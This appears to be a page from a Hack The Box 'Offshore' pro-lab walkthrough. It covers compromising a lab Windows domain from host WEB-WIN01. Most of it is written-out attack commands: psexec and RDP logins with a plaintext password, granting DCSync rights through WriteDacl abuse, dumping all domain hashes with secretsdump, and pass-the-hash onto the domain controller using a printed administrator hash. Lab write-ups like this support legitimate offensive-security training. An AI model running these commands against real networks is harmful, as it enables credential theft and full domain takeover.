# 7. 172.16.1.24 (WEB WIN01)   Part 2

> Imported from `/tmp/opencode/htb_archives/pro/Offshore/Offshore/1. CORP/7. 172.16.1.24 (WEB-WIN01) - Part 2.pdf`
> Category: `web`

## Page 1

172.16.1.24 (WEB-WIN01) - Part 2

172.16.1.24 (WEB-WIN01) - Part 2

Now we can authenticate into this computer with both psexec and RDP

   psexec

 proxychains psexec.py CORP.local/cyber_adm:'Password1234!'@172.16.1.24


   RDP method

 proxychains xfreerdp /v:172.16.1.24 /u:cyber_adm /p:'Password1234!'


DCSync Attack

Since WEB-WIN01 has WriteDacl permission to DC01, we can easily add right to cyber_adm to
perform DCSync




Add cyber_adm to ACL Group to perform DCSync

 Add-DomainObjectAcl -TargetIdentity "DC=corp,DC=local" -PrincipalIdentity
 Cyber_Adm -Rights DCSync -Verbose


Since we know that cyber_adm has a permission to do DCSync attack. Lets do secretsdump and get all
domain hashes

 proxychains secretsdump.py CORP.local/cyber_adm@172.16.1.5 -dc-ip
 172.16.1.5

## Page 2

We have now owned the dc with domain administrator's hash. We can just psexec into every machine

 proxychains psexec.py corp.local/administrator@172.16.1.5 hashes
 aad3b435b51404eeaad3b435b51404ee:0109d7e72fcfe404186c4079ba6cf79c
